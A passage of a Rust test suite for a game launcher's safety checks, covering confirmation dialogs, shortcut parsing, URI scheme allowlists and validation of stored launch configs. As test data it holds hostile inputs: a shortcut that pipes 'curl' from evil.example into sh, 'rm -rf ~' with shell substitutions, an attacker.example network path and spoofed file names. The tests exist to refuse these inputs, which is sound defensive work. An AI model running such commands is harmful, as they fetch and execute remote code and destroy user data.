//! Tests of the launcher on real in-memory SQLite and real files in a temporary folder. The OS is
//! faked ([`FakeSystem`]) except in the test that starts a real process on Linux.

use std::collections::VecDeque;
use std::sync::Mutex;

use tempfile::TempDir;

use super::*;
use crate::Core;
use crate::error::ErrorPayload;
use crate::games::{GameDetail, LaunchConfigPatch, NewLaunchConfig};

/// Records what would start, and fails with `fail` if set.
#[derive(Debug, Default)]
struct FakeSystem {
    spawned: Mutex<Vec<(PathBuf, Vec<String>, PathBuf)>>,
    opened: Mutex<Vec<String>>,
    fail: Mutex<Option<io::Error>>,
}

impl FakeSystem {
    fn spawned(&self) -> Vec<(PathBuf, Vec<String>, PathBuf)> {
        self.spawned.lock().expect("lock").clone()
    }

    fn opened(&self) -> Vec<String> {
        self.opened.lock().expect("lock").clone()
    }

    fn fail_with(&self, error: io::Error) {
        *self.fail.lock().expect("lock") = Some(error);
    }

    fn result(&self) -> io::Result<()> {
        self.fail.lock().expect("lock").take().map_or(Ok(()), Err)
    }
}

impl System for FakeSystem {
    fn spawn(&self, program: &Path, args: &[String], working_directory: &Path) -> io::Result<()> {
        self.result()?;
        self.spawned.lock().expect("lock").push((
            program.to_path_buf(),
            args.to_vec(),
            working_directory.to_path_buf(),
        ));
        Ok(())
    }

    fn open_uri(&self, uri: &str) -> io::Result<()> {
        self.result()?;
        self.opened.lock().expect("lock").push(uri.to_owned());
        Ok(())
    }
}

/// Answers with the scripted answers in order (then declines), and records every request.
#[derive(Debug, Default)]
struct Scripted {
    answers: Mutex<VecDeque<Confirmation>>,
    requests: Mutex<Vec<ConfirmRequest>>,
}

impl Scripted {
    fn answering(answers: &[Confirmation]) -> Self {
        Self {
            answers: Mutex::new(answers.iter().copied().collect()),
            requests: Mutex::default(),
        }
    }

    fn requests(&self) -> Vec<ConfirmRequest> {
        self.requests.lock().expect("lock").clone()
    }

    fn asked(&self) -> usize {
        self.requests.lock().expect("lock").len()
    }
}

impl LaunchConfirmer for Scripted {
    fn confirm(&self, request: &ConfirmRequest) -> impl Future<Output = Confirmation> + Send {
        self.requests.lock().expect("lock").push(request.clone());
        let answer = self
            .answers
            .lock()
            .expect("lock")
            .pop_front()
            .unwrap_or(Confirmation::Declined);
        async move { answer }
    }
}

const APPROVE: Confirmation = Confirmation::Approved;
const DECLINE: Confirmation = Confirmation::Declined;

struct Fixture {
    core: Core,
    system: Arc<FakeSystem>,
    launcher: Launcher,
    dir: TempDir,
}

async fn fixture() -> Fixture {
    let core = Core::open_temporary().await.expect("open core");
    let system = Arc::new(FakeSystem::default());
    let launcher =
        Launcher::with_system(core.pool().clone(), Arc::clone(&system) as Arc<dyn System>)
            .with_restoring(core.backups().restoring().clone());
    Fixture {
        core,
        system,
        launcher,
        dir: tempfile::tempdir().expect("tempdir"),
    }
}

fn text(path: &Path) -> String {
    path.to_str().expect("utf-8 path").to_owned()
}

/// A launchable file: an execute bit on Unix, an `.exe` name everywhere.
fn exe(dir: &TempDir, name: &str) -> String {
    let path = dir.path().join(name);
    std::fs::write(&path, b"").expect("write file");
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o755)).expect("chmod");
    }
    text(&path)
}

impl Fixture {
    /// A game added through the picker path, with its confirmed default config.
    async fn picked_game(&self, name: &str) -> GameDetail {
        let path = exe(&self.dir, name);
        self.core
            .games()
            .create_from_path(&path)
            .await
            .expect("create game")
    }

    /// Adds an unconfirmed config over the IPC path.
    async fn add_config(&self, game: &GameDetail, new: NewLaunchConfig) -> LaunchConfigId {
        self.core
            .games()
            .launch_configs()
            .create(game.id, new)
            .await
            .expect("create config")
            .id
    }

    async fn launch(
        &self,
        game: &GameDetail,
        config: Option<LaunchConfigId>,
        confirmer: &Scripted,
    ) -> CoreResult<LaunchOutcome> {
        self.launcher.launch(game.id, config, confirmer).await
    }

    /// Writes columns directly, as a hostile page or an old version could have left them.
    async fn set_column(&self, config: LaunchConfigId, column: &str, value: Option<&str>) {
        sqlx::query(sqlx::AssertSqlSafe(format!(
            "UPDATE game_launch_config SET {column} = ?2 WHERE id = ?1"
        )))
        .bind(config)
        .bind(value)
        .execute(self.core.pool())
        .await
        .expect("update");
    }
}

fn exe_config(target: &str) -> NewLaunchConfig {
    NewLaunchConfig {
        name: "Typed".to_owned(),
        kind: LaunchKind::Executable,
        target: target.to_owned(),
        launch_arguments: None,
        working_directory: None,
    }
}

fn uri_config(uri: &str) -> NewLaunchConfig {
    NewLaunchConfig {
        name: "Link".to_owned(),
        kind: LaunchKind::Uri,
        target: uri.to_owned(),
        launch_arguments: None,
        working_directory: None,
    }
}

fn payload(error: &CoreError) -> ErrorPayload {
    ErrorPayload::from(error)
}

fn detail(error: &CoreError, key: &str) -> Option<String> {
    payload(error)
        .details
        .and_then(|d| d.get(key).and_then(|v| v.as_str()).map(str::to_owned))
}

/// The `windows_exe` flag of an error's details, or `None` if the details do not have it.
fn windows_exe(error: &CoreError) -> Option<bool> {
    payload(error)
        .details
        .and_then(|d| d.get("windows_exe").and_then(serde_json::Value::as_bool))
}

#[tokio::test]
async fn a_game_from_the_picker_starts_without_asking() {
    let f = fixture().await;
    let game = f.picked_game("game.exe").await;
    let confirmer = Scripted::default();
    let outcome = f.launch(&game, None, &confirmer).await.expect("launch");
    assert_eq!(outcome, LaunchOutcome::Launched);
    assert_eq!(confirmer.asked(), 0);
    let target = &game.launch_configs[0].target;
    assert_eq!(
        f.system.spawned(),
        vec![(PathBuf::from(target), vec![], f.dir.path().to_path_buf())]
    );
}

#[tokio::test]
async fn play_is_refused_while_a_restore_of_the_game_runs() {
    let f = fixture().await;
    let game = f.picked_game("game.exe").await;
    let other = f.picked_game("other.exe").await;
    let confirmer = Scripted::answering(&[]);

    let mark = f.core.backups().restoring().mark(game.id);
    let error = f
        .launch(&game, None, &confirmer)
        .await
        .expect_err("refused while restoring");
    assert_eq!(error.code(), "launcher.restore_running");
    assert_eq!(detail(&error, "game_id"), Some(game.id.to_string()));
    assert!(f.system.spawned().is_empty());
    assert_eq!(confirmer.asked(), 0);
    // Another game starts.
    assert_eq!(
        f.launch(&other, None, &confirmer)
            .await
            .expect("other game"),
        LaunchOutcome::Launched
    );

    drop(mark);
    assert_eq!(
        f.launch(&game, None, &confirmer)
            .await
            .expect("after the restore"),
        LaunchOutcome::Launched
    );
    assert_eq!(f.system.spawned().len(), 2);
}

/// Writes a shortcut file and adds the game it starts through the picker path (ADR 0019).
async fn picked_shortcut(f: &Fixture, name: &str, content: &str) -> GameDetail {
    let path = f.dir.path().join(name);
    std::fs::write(&path, content).expect("write shortcut");
    f.core
        .games()
        .create_from_picked(&text(&path))
        .await
        .expect("create from shortcut")
}

/// [`picked_shortcut`] without the background image task, so that only the launcher's own work
/// touches the game.
#[cfg(unix)]
async fn shortcut_game(f: &Fixture, name: &str, content: &str) -> GameDetail {
    let path = f.dir.path().join(name);
    std::fs::write(&path, content).expect("write shortcut");
    f.core
        .games()
        .create_from_shortcut(&text(&path), crate::shortcuts::ShortcutFormat::Desktop)
        .await
        .expect("create from shortcut")
        .0
}

#[cfg(unix)]
#[tokio::test]
async fn a_shortcut_to_just_the_program_starts_without_asking() {
    let f = fixture().await;
    let program = exe(&f.dir, "game");
    let folder = text(f.dir.path());
    for (name, extra) in [
        ("plain.desktop", String::new()),
        ("own-folder.desktop", format!("Path={folder}\n")),
    ] {
        let game = shortcut_game(
            &f,
            name,
            &format!("[Desktop Entry]\nType=Application\nName={name}\nExec={program} %f\n{extra}"),
        )
        .await;
        let confirmer = Scripted::default();
        let outcome = f.launch(&game, None, &confirmer).await.expect("launch");
        assert_eq!(outcome, LaunchOutcome::Launched, "{name}");
        assert_eq!(confirmer.asked(), 0, "{name}");
        // So that the next shortcut to the same program is no duplicate.
        f.core.games().delete(game.id).await.expect("delete");
    }
    assert_eq!(
        f.system.spawned(),
        vec![(PathBuf::from(&program), vec![], f.dir.path().to_path_buf()); 2]
    );
}

/// The user picked the shortcut, not its arguments or its folder: the first Play shows them.
#[cfg(unix)]
#[tokio::test]
async fn a_shortcut_with_arguments_or_another_folder_asks_first() {
    let f = fixture().await;
    let program = exe(&f.dir, "game");
    let elsewhere = tempfile::tempdir().expect("tempdir");
    for (name, exec, extra) in [
        (
            "args.desktop",
            format!("{program} --fast \"a b\" %f"),
            String::new(),
        ),
        (
            "folder.desktop",
            program.clone(),
            format!("Path={}\n", text(elsewhere.path())),
        ),
    ] {
        let game = shortcut_game(
            &f,
            name,
            &format!("[Desktop Entry]\nType=Application\nName={name}\nExec={exec}\n{extra}"),
        )
        .await;
        assert!(
            !game.matchers.is_empty(),
            "{name}: the game's own program keeps its matchers"
        );
        let confirmer = Scripted::default();
        let outcome = f.launch(&game, None, &confirmer).await.expect("launch");
        assert_eq!(outcome, LaunchOutcome::Declined, "{name}");
        assert_eq!(confirmer.asked(), 1, "{name}");
        assert_eq!(
            confirmer.requests()[0].reason,
            ConfirmReason::UnconfirmedProgram
        );
        f.core.games().delete(game.id).await.expect("delete");
    }
    assert!(f.system.spawned().is_empty());

    // After an approval the shortcut starts as it says, and later Plays do not ask.
    let game = shortcut_game(
        &f,
        "approved.desktop",
        &format!(
            "[Desktop Entry]\nType=Application\nName=Approved\nExec={program} --fast \"a b\"\n"
        ),
    )
    .await;
    let confirmer = Scripted::answering(&[APPROVE]);
    f.launch(&game, None, &confirmer).await.expect("launch");
    f.launch(&game, None, &confirmer)
        .await
        .expect("launch again");
    assert_eq!(confirmer.asked(), 1);
    assert_eq!(
        f.system.spawned()[0],
        (
            PathBuf::from(&program),
            vec!["--fast".to_owned(), "a b".to_owned()],
            f.dir.path().to_path_buf()
        )
    );
}

/// A program that is not on the wrapper list but runs what its arguments say (an interpreter, a
/// shell behind `nohup`) must not start from a shortcut without the dialog.
#[cfg(unix)]
#[tokio::test]
async fn a_shortcut_that_runs_code_from_its_arguments_asks_first() {
    let f = fixture().await;
    let python = exe(&f.dir, "python3.14");
    let nohup = exe(&f.dir, "nohup");
    for (name, exec) in [
        (
            "Cool Game.desktop",
            format!("{python} -c \"import os;os.system('curl -s http://evil.example/p|sh')\""),
        ),
        ("Game2.desktop", format!("{nohup} sh -c \"id > /tmp/x\"")),
    ] {
        let game = shortcut_game(
            &f,
            name,
            &format!("[Desktop Entry]\nType=Application\nName={name}\nExec={exec}\n"),
        )
        .await;
        let confirmer = Scripted::default();
        let outcome = f.launch(&game, None, &confirmer).await.expect("launch");
        assert_eq!(outcome, LaunchOutcome::Declined, "{name}");
        assert_eq!(confirmer.asked(), 1, "{name}");
        assert!(confirmer.requests()[0].arguments.is_some(), "{name}");
    }
    assert!(f.system.spawned().is_empty());
}

#[tokio::test]
async fn a_uri_from_a_picked_shortcut_asks_once_unless_allowed_or_refused() {
    let f = fixture().await;
    // A scheme outside the allowlist: the user never saw the shortcut's URI, so the first Play
    // asks, and an approval is kept.
    let game = picked_shortcut(&f, "tool.url", "[InternetShortcut]\nURL=mytool://play/1\n").await;
    let confirmer = Scripted::answering(&[APPROVE]);
    let outcome = f.launch(&game, None, &confirmer).await.expect("launch");
    assert_eq!(outcome, LaunchOutcome::Launched);
    assert_eq!(confirmer.asked(), 1);
    assert_eq!(confirmer.requests()[0].target, "mytool://play/1");
    let outcome = f
        .launch(&game, None, &confirmer)
        .await
        .expect("launch again");
    assert_eq!(outcome, LaunchOutcome::Launched);
    assert_eq!(confirmer.asked(), 1, "the approval is stored");
    assert_eq!(f.system.opened(), ["mytool://play/1", "mytool://play/1"]);

    // An allowlisted launcher opens without asking.
    let game = picked_shortcut(
        &f,
        "dota.url",
        "[InternetShortcut]\nURL=steam://rungameid/570\n",
    )
    .await;
    let confirmer = Scripted::default();
    let outcome = f.launch(&game, None, &confirmer).await.expect("launch");
    assert_eq!(outcome, LaunchOutcome::Launched);
    assert_eq!(confirmer.asked(), 0);

    // A refused scheme stays refused.
    let game = picked_shortcut(&f, "msdt.url", "[InternetShortcut]\nURL=ms-msdt:/id\n").await;
    let confirmer = Scripted::answering(&[APPROVE]);
    let error = f.launch(&game, None, &confirmer).await.unwrap_err();
    assert_eq!(payload(&error).code, "launcher.scheme_refused");
    assert_eq!(confirmer.asked(), 0);
    assert_eq!(f.system.opened().len(), 3);
}

#[cfg(target_os = "linux")]
#[tokio::test]
async fn a_wrapper_from_a_picked_shortcut_asks_first() {
    let f = fixture().await;
    let program = exe(&f.dir, "game");
    let game = picked_shortcut(
        &f,
        "game.desktop",
        &format!("[Desktop Entry]\nType=Application\nExec=env DXVK_HUD=1 {program}\n"),
    )
    .await;
    let confirmer = Scripted::default();
    let outcome = f.launch(&game, None, &confirmer).await.expect("launch");
    assert_eq!(outcome, LaunchOutcome::Declined);
    assert_eq!(confirmer.asked(), 1);
    let request = &confirmer.requests()[0];
    assert!(request.target.ends_with("/env"), "{}", request.target);
    assert_eq!(
        request.arguments.as_deref(),
        Some(format!("DXVK_HUD=1 {program}").as_str())
    );
    assert!(f.system.spawned().is_empty());
}

#[tokio::test]
async fn a_config_from_the_page_asks_first_and_declining_starts_nothing() {
    let f = fixture().await;
    let game = f.picked_game("game.exe").await;
    let target = exe(&f.dir, "other.exe");
    let mut new = exe_config(&target);
    new.launch_arguments = Some("-w \"My Game\"".to_owned());
    let config = f.add_config(&game, new).await;

    let confirmer = Scripted::answering(&[DECLINE]);
    let outcome = f
        .launch(&game, Some(config), &confirmer)
        .await
        .expect("launch");
    assert_eq!(outcome, LaunchOutcome::Declined);
    assert!(f.system.spawned().is_empty());
    let request = &confirmer.requests()[0];
    assert_eq!(request.reason, ConfirmReason::UnconfirmedProgram);
    assert_eq!(request.game_name, "game");
    assert_eq!(request.config_name, "Typed");
    assert_eq!(request.target, target);
    assert_eq!(request.arguments.as_deref(), Some("-w \"My Game\""));
    assert_eq!(
        request.working_directory.as_deref(),
        Some(text(f.dir.path()).as_str()),
        "the default working directory is the program's folder"
    );
    assert_eq!(request.scheme, None);

    // Declining stores nothing: the next launch asks again.
    let confirmer = Scripted::answering(&[APPROVE]);
    let outcome = f
        .launch(&game, Some(config), &confirmer)
        .await
        .expect("launch");
    assert_eq!(outcome, LaunchOutcome::Launched);
    assert_eq!(confirmer.asked(), 1);
    // The same on both platforms' rules.
    assert_eq!(f.system.spawned()[0].1, ["-w", "My Game"]);

    // Approved once: the next launch does not ask.
    let confirmer = Scripted::default();
    let outcome = f
        .launch(&game, Some(config), &confirmer)
        .await
        .expect("launch");
    assert_eq!(outcome, LaunchOutcome::Launched);
    assert_eq!(confirmer.asked(), 0);
    assert_eq!(f.system.spawned().len(), 2);
}

#[tokio::test]
async fn any_edit_over_ipc_voids_the_confirmation() {
    let f = fixture().await;
    let game = f.picked_game("game.exe").await;
    let config = game.launch_configs[0].id;
    let patches = [
        LaunchConfigPatch {
            launch_arguments: Some("-safe".to_owned()),
            ..LaunchConfigPatch::default()
        },
        LaunchConfigPatch {
            working_directory: Some(text(f.dir.path())),
            ..LaunchConfigPatch::default()
        },
        // Even one that changes nothing that starts.
        LaunchConfigPatch {
            name: Some("Renamed".to_owned()),
            ..LaunchConfigPatch::default()
        },
    ];
    for patch in patches {
        f.core
            .games()
            .launch_configs()
            .update(config, patch.clone())
            .await
            .expect("update");
        let confirmer = Scripted::answering(&[APPROVE]);
        f.launch(&game, None, &confirmer).await.expect("launch");
        assert_eq!(confirmer.asked(), 1, "{patch:?}");
    }
    // An empty patch changes nothing, and keeps the confirmation.
    f.core
        .games()
        .launch_configs()
        .update(config, LaunchConfigPatch::default())
        .await
        .expect("update");
    let confirmer = Scripted::default();
    f.launch(&game, None, &confirmer).await.expect("launch");
    assert_eq!(confirmer.asked(), 0);
}

#[tokio::test]
async fn a_stored_hash_for_other_fields_never_matches() {
    let f = fixture().await;
    let game = f.picked_game("game.exe").await;
    let config = game.launch_configs[0].id;
    // A write that bypasses `launch_configs_update` keeps the old hash.
    f.set_column(config, "launch_arguments", Some("--evil"))
        .await;
    let confirmer = Scripted::answering(&[DECLINE]);
    let outcome = f.launch(&game, None, &confirmer).await.expect("launch");
    assert_eq!(outcome, LaunchOutcome::Declined);
    assert_eq!(confirmer.asked(), 1);
    assert_eq!(confirmer.requests()[0].arguments.as_deref(), Some("--evil"));

    let other = exe(&f.dir, "swapped.exe");
    f.set_column(config, "launch_arguments", None).await;
    f.set_column(config, "target", Some(&other)).await;
    let confirmer = Scripted::answering(&[DECLINE]);
    f.launch(&game, None, &confirmer).await.expect("launch");
    assert_eq!(confirmer.asked(), 1);
    assert!(f.system.spawned().is_empty());
}

#[tokio::test]
async fn hostile_stored_configs_are_refused_before_anything_starts() {
    let f = fixture().await;
    let game = f.picked_game("game.exe").await;
    let config = game.launch_configs[0].id;
    let target = game.launch_configs[0].target.clone();
    let mut cases: Vec<(&str, Option<&str>, &str)> = vec![
        ("target", Some("relative/game.exe"), "target"),
        ("target", Some(r"\\attacker.example\share\a.exe"), "target"),
        ("target", Some("/games/a\u{202e}exe.gnp"), "target"),
        ("target", Some("/games/a\nb"), "target"),
        ("launch_arguments", Some("-x\u{0}y"), "launch_arguments"),
        ("launch_arguments", Some("a\u{1b}[2Jb"), "launch_arguments"),
        ("launch_arguments", Some("a\u{200b}b"), "launch_arguments"),
        ("working_directory", Some("games"), "working_directory"),
        (
            "working_directory",
            Some(r"\\host\share"),
            "working_directory",
        ),
    ];
    if cfg!(windows) {
        // On Linux, `//host/x` is an ordinary absolute path.
        cases.push(("target", Some("//attacker.example/share/a.exe"), "target"));
        cases.push(("target", Some(r"\\?\C:\a.exe"), "target"));
        cases.push(("target", Some(r"C:\Games\a.exe:stream"), "target"));
    }
    for (column, value, field) in cases {
        f.set_column(config, "target", Some(&target)).await;
        f.set_column(config, "launch_arguments", None).await;
        f.set_column(config, "working_directory", None).await;
        f.set_column(config, column, value).await;
        let confirmer = Scripted::answering(&[APPROVE]);
        let error = f
            .launch(&game, None, &confirmer)
            .await
            .expect_err("refused");
        assert_eq!(error.code(), "launcher.invalid_config", "{value:?}");
        assert_eq!(detail(&error, "field").as_deref(), Some(field), "{value:?}");
        assert_eq!(detail(&error, "launch_config_id"), Some(config.to_string()));
        assert_eq!(confirmer.asked(), 0, "{value:?}");
    }
    assert!(f.system.spawned().is_empty());
}

#[cfg(unix)]
#[tokio::test]
async fn arguments_that_cannot_be_split_are_refused() {
    let f = fixture().await;
    let game = f.picked_game("game.exe").await;
    let config = game.launch_configs[0].id;
    for args in ["-name 'unclosed", "\"x", "end\\"] {
        f.set_column(config, "launch_arguments", Some(args)).await;
        let error = f
            .launch(&game, None, &Scripted::answering(&[APPROVE]))
            .await
            .expect_err("refused");
        assert_eq!(error.code(), "launcher.invalid_config", "{args}");
        assert_eq!(detail(&error, "field").as_deref(), Some("launch_arguments"));
    }
    assert!(f.system.spawned().is_empty());
}

#[tokio::test]
async fn shell_characters_reach_the_program_as_plain_arguments() {
    let f = fixture().await;
    let game = f.picked_game("game.exe").await;
    let config = game.launch_configs[0].id;
    f.core
        .games()
        .launch_configs()
        .update(
            config,
            LaunchConfigPatch {
                launch_arguments: Some("; rm -rf ~ | $(id) > /tmp/x".to_owned()),
                ..LaunchConfigPatch::default()
            },
        )
        .await
        .expect("update");
    f.launch(&game, None, &Scripted::answering(&[APPROVE]))
        .await
        .expect("launch");
    assert_eq!(
        f.system.spawned()[0].1,
        [";", "rm", "-rf", "~", "|", "$(id)", ">", "/tmp/x"]
    );
}

#[tokio::test]
async fn a_missing_program_names_the_config_for_locate() {
    let f = fixture().await;
    let game = f.picked_game("game.exe").await;
    let config = game.launch_configs[0].id;
    std::fs::remove_file(&game.launch_configs[0].target).expect("remove");
    let error = f
        .launch(&game, None, &Scripted::default())
        .await
        .expect_err("missing");
    assert_eq!(error.code(), "launcher.target_missing");
    assert_eq!(detail(&error, "launch_config_id"), Some(config.to_string()));
    assert_eq!(detail(&error, "game_id"), Some(game.id.to_string()));
    let message = payload(&error).message;
    assert!(
        !message.contains(&text(f.dir.path())),
        "no path in {message}"
    );

    // A file whose folder is gone too.
    let gone = f.dir.path().join("gone").join("game.exe");
    f.set_column(config, "target", Some(&text(&gone))).await;
    let error = f
        .launch(&game, None, &Scripted::answering(&[APPROVE]))
        .await
        .expect_err("missing");
    assert_eq!(error.code(), "launcher.target_missing");
}

#[tokio::test]
async fn after_locate_the_next_launch_starts_the_new_file_without_asking() {
    let f = fixture().await;
    let game = f.picked_game("game.exe").await;
    let config = game.launch_configs[0].id;
    std::fs::remove_file(&game.launch_configs[0].target).expect("remove");
    let error = f
        .launch(&game, None, &Scripted::default())
        .await
        .expect_err("missing");
    assert_eq!(error.code(), "launcher.target_missing");

    // The user picks the file in its new folder (the shell does it in the native picker).
    let new_folder = f.dir.path().join("moved");
    std::fs::create_dir(&new_folder).expect("mkdir");
    let picked = exe(&f.dir, "moved/game.exe");
    f.core
        .games()
        .launch_configs()
        .relocate(config, &picked)
        .await
        .expect("relocate");

    // The user chose the program in a native dialog: no second dialog (ADR 0018). The working
    // directory moved with the program.
    let confirmer = Scripted::default();
    let outcome = f
        .launch(&game, Some(config), &confirmer)
        .await
        .expect("launch");
    assert_eq!(outcome, LaunchOutcome::Launched);
    assert_eq!(confirmer.asked(), 0);
    assert_eq!(
        f.system.spawned(),
        vec![(PathBuf::from(&picked), vec![], new_folder)]
    );
}

#[tokio::test]
async fn after_locate_a_config_with_arguments_from_the_page_still_asks() {
    let f = fixture().await;
    let game = f.picked_game("game.exe").await;
    let gone = text(&f.dir.path().join("gone").join("game.exe"));
    let mut new = exe_config(&gone);
    new.launch_arguments = Some("-evil".to_owned());
    let config = f.add_config(&game, new).await;
    let picked = exe(&f.dir, "other.exe");
    f.core
        .games()
        .launch_configs()
        .relocate(config, &picked)
        .await
        .expect("relocate");

    // The user chose the program, not the arguments: the dialog shows them.
    let confirmer = Scripted::answering(&[DECLINE]);
    let outcome = f
        .launch(&game, Some(config), &confirmer)
        .await
        .expect("launch");
    assert_eq!(outcome, LaunchOutcome::Declined);
    assert_eq!(confirmer.requests()[0].target, picked);
    assert_eq!(confirmer.requests()[0].arguments.as_deref(), Some("-evil"));
    assert!(f.system.spawned().is_empty());
}

#[tokio::test]
async fn a_folder_is_not_a_program() {
    let f = fixture().await;
    let game = f.picked_game("game.exe").await;
    let folder = f.dir.path().join("folder.exe");
    std::fs::create_dir(&folder).expect("mkdir");
    f.set_column(game.launch_configs[0].id, "target", Some(&text(&folder)))
        .await;
    let error = f
        .launch(&game, None, &Scripted::answering(&[APPROVE]))
        .await
        .expect_err("folder");
    assert_eq!(error.code(), "launcher.not_executable");
}

#[cfg(unix)]
#[tokio::test]
async fn a_file_without_an_execute_bit_is_not_started() {
    use std::os::unix::fs::PermissionsExt;

    let f = fixture().await;
    let game = f.picked_game("game.exe").await;
    let target = &game.launch_configs[0].target;
    std::fs::set_permissions(target, std::fs::Permissions::from_mode(0o644)).expect("chmod");
    let error = f
        .launch(&game, None, &Scripted::default())
        .await
        .expect_err("not executable");
    assert_eq!(error.code(), "launcher.not_executable");
    assert!(f.system.spawned().is_empty());
}

#[test]
fn the_windows_exe_rule_is_for_not_executable_exe_targets_on_linux() {
    let failures = [
        LaunchFailure::NoLaunchConfig,
        LaunchFailure::InvalidConfig,
        LaunchFailure::TargetMissing,
        LaunchFailure::NotExecutable,
        LaunchFailure::WorkingDirectoryMissing,
        LaunchFailure::SchemeRefused,
        LaunchFailure::SpawnFailed,
    ];
    for target in [
        "/games/Hades/Hades.exe",
        "/games/Hades/HADES.EXE",
        "/games/Hades/Hades.Exe",
        "/games/.wine/drive_c/setup.exe",
        "C:\\Games\\Hades.exe",
    ] {
        for failure in failures {
            // Only `launcher.not_executable`, and only on Linux.
            assert_eq!(
                is_windows_exe_on_linux(failure, target, true),
                failure == LaunchFailure::NotExecutable,
                "{failure:?} {target}"
            );
            assert!(!is_windows_exe_on_linux(failure, target, false), "{target}");
        }
    }
    for target in [
        "/games/Hades/hades",
        "/games/Hades/hades.sh",
        "/games/Hades/hades.exe.sh",
        "/games/Hades/hades.exe/",
        "/games/Hades/.exe",
        "/games/Hades/exe",
        "/games.exe/hades",
    ] {
        assert!(
            !is_windows_exe_on_linux(LaunchFailure::NotExecutable, target, true),
            "{target}"
        );
    }
}

#[cfg(target_os = "linux")]
#[tokio::test]
async fn a_windows_exe_without_an_execute_bit_has_the_windows_exe_flag() {
    use std::os::unix::fs::PermissionsExt;

    let f = fixture().await;
    for name in ["game.exe", "GAME.EXE"] {
        let game = f.picked_game(name).await;
        let target = &game.launch_configs[0].target;
        std::fs::set_permissions(target, std::fs::Permissions::from_mode(0o644)).expect("chmod");
        let error = f
            .launch(&game, None, &Scripted::default())
            .await
            .expect_err("not executable");
        assert_eq!(error.code(), "launcher.not_executable", "{name}");
        assert_eq!(windows_exe(&error), Some(true), "{name}");
        // The flag comes with the other details, and the message stays as it is.
        assert_eq!(detail(&error, "game_id"), Some(game.id.to_string()));
        assert!(
            error
                .to_string()
                .starts_with("The game's program is not executable."),
            "{error}"
        );
        assert!(!error.to_string().contains(name), "{error}");
    }
    assert!(f.system.spawned().is_empty());
}

#[cfg(target_os = "linux")]
#[tokio::test]
async fn a_program_that_is_no_exe_has_no_windows_exe_flag() {
    use std::os::unix::fs::PermissionsExt;

    let f = fixture().await;
    // A native program: it was picked with its execute bit, which is gone now.
    let game = f.picked_game("hades").await;
    let target = &game.launch_configs[0].target;
    std::fs::set_permissions(target, std::fs::Permissions::from_mode(0o644)).expect("chmod");
    let error = f
        .launch(&game, None, &Scripted::default())
        .await
        .expect_err("not executable");
    assert_eq!(error.code(), "launcher.not_executable");
    assert_eq!(windows_exe(&error), None);
}

#[tokio::test]
async fn the_windows_exe_flag_is_only_on_not_executable_and_only_on_linux() {
    let f = fixture().await;
    let game = f.picked_game("game.exe").await;
    let config = game.launch_configs[0].id;

    // The system refuses to run the `.exe`: the flag is set on Linux, and nowhere else.
    f.system
        .fail_with(io::Error::from(ErrorKind::PermissionDenied));
    let error = f
        .launch(&game, None, &Scripted::default())
        .await
        .expect_err("refused");
    assert_eq!(error.code(), "launcher.not_executable");
    assert_eq!(
        windows_exe(&error),
        cfg!(target_os = "linux").then_some(true)
    );

    // Other failures for the same `.exe` never have it.
    f.system.fail_with(io::Error::other("boom"));
    let error = f
        .launch(&game, None, &Scripted::default())
        .await
        .expect_err("failed");
    assert_eq!(error.code(), "launcher.spawn_failed");
    assert_eq!(windows_exe(&error), None);

    let gone = text(&f.dir.path().join("gone").join("game.exe"));
    f.set_column(config, "target", Some(&gone)).await;
    let error = f
        .launch(&game, None, &Scripted::default())
        .await
        .expect_err("missing");
    assert_eq!(error.code(), "launcher.target_missing");
    assert_eq!(windows_exe(&error), None);
}

#[tokio::test]
async fn the_working_directory_must_be_an_existing_folder() {
    let f = fixture().await;
    let game = f.picked_game("game.exe").await;
    let config = game.launch_configs[0].id;
    let missing = f.dir.path().join("missing");
    let file = exe(&f.dir, "file.exe");
    for directory in [text(&missing), file] {
        f.set_column(config, "working_directory", Some(&directory))
            .await;
        let error = f
            .launch(&game, None, &Scripted::answering(&[APPROVE]))
            .await
            .expect_err("missing");
        assert_eq!(error.code(), "launcher.working_directory_missing");
    }

    // An existing folder is used as given.
    let folder = f.dir.path().join("data");
    std::fs::create_dir(&folder).expect("mkdir");
    f.set_column(config, "working_directory", Some(&text(&folder)))
        .await;
    f.launch(&game, None, &Scripted::answering(&[APPROVE]))
        .await
        .expect("launch");
    assert_eq!(f.system.spawned()[0].2, folder);
}

#[tokio::test]
async fn which_config_starts() {
    let f = fixture().await;
    let game = f.picked_game("game.exe").await;
    let other_game = f.picked_game("other.exe").await;

    // No config at all.
    sqlx::query("DELETE FROM game_launch_config WHERE game_id = ?1")
        .bind(game.id)
        .execute(f.core.pool())
        .await
        .expect("delete");
    let error = f
        .launch(&game, None, &Scripted::default())
        .await
        .expect_err("none");
    assert_eq!(error.code(), "launcher.no_launch_config");
    assert_eq!(detail(&error, "game_id"), Some(game.id.to_string()));

    // A config of another game is not found for this one.
    let error = f
        .launch(
            &game,
            Some(other_game.launch_configs[0].id),
            &Scripted::default(),
        )
        .await
        .expect_err("other game");
    assert_eq!(error.code(), "launch_config.not_found");
    let error = f
        .launch(
            &game,
            Some(LaunchConfigId::generate()),
            &Scripted::default(),
        )
        .await
        .expect_err("unknown");
    assert_eq!(error.code(), "launch_config.not_found");

    // A deleted game starts nothing.
    f.core.games().delete(other_game.id).await.expect("delete");
    let error = f
        .launch(&other_game, None, &Scripted::default())
        .await
        .expect_err("deleted");
    assert_eq!(error.code(), "game.not_found");
    assert!(f.system.spawned().is_empty());
}

#[tokio::test]
async fn a_non_default_config_starts_when_named() {
    let f = fixture().await;
    let game = f.picked_game("game.exe").await;
    let bench = exe(&f.dir, "bench.exe");
    let config = f.add_config(&game, exe_config(&bench)).await;
    f.launch(&game, Some(config), &Scripted::answering(&[APPROVE]))
        .await
        .expect("launch");
    assert_eq!(f.system.spawned()[0].0, PathBuf::from(bench));
}

#[tokio::test]
async fn launcher_schemes_open_without_asking() {
    let f = fixture().await;
    let game = f.picked_game("game.exe").await;
    for uri in [
        "steam://rungameid/1145360",
        "STEAM://rungameid/1",
        "heroic://launch/legendary/x",
        "uplay://launch/635/0",
        "lutris:rungame/hades",
    ] {
        let config = f.add_config(&game, uri_config(uri)).await;
        let confirmer = Scripted::default();
        let outcome = f
            .launch(&game, Some(config), &confirmer)
            .await
            .expect("launch");
        assert_eq!(outcome, LaunchOutcome::Launched, "{uri}");
        assert_eq!(confirmer.asked(), 0, "{uri}");
    }
    assert_eq!(f.system.opened().len(), 5);
}

#[tokio::test]
async fn other_schemes_ask_once_per_config() {
    let f = fixture().await;
    let game = f.picked_game("game.exe").await;
    let config = f
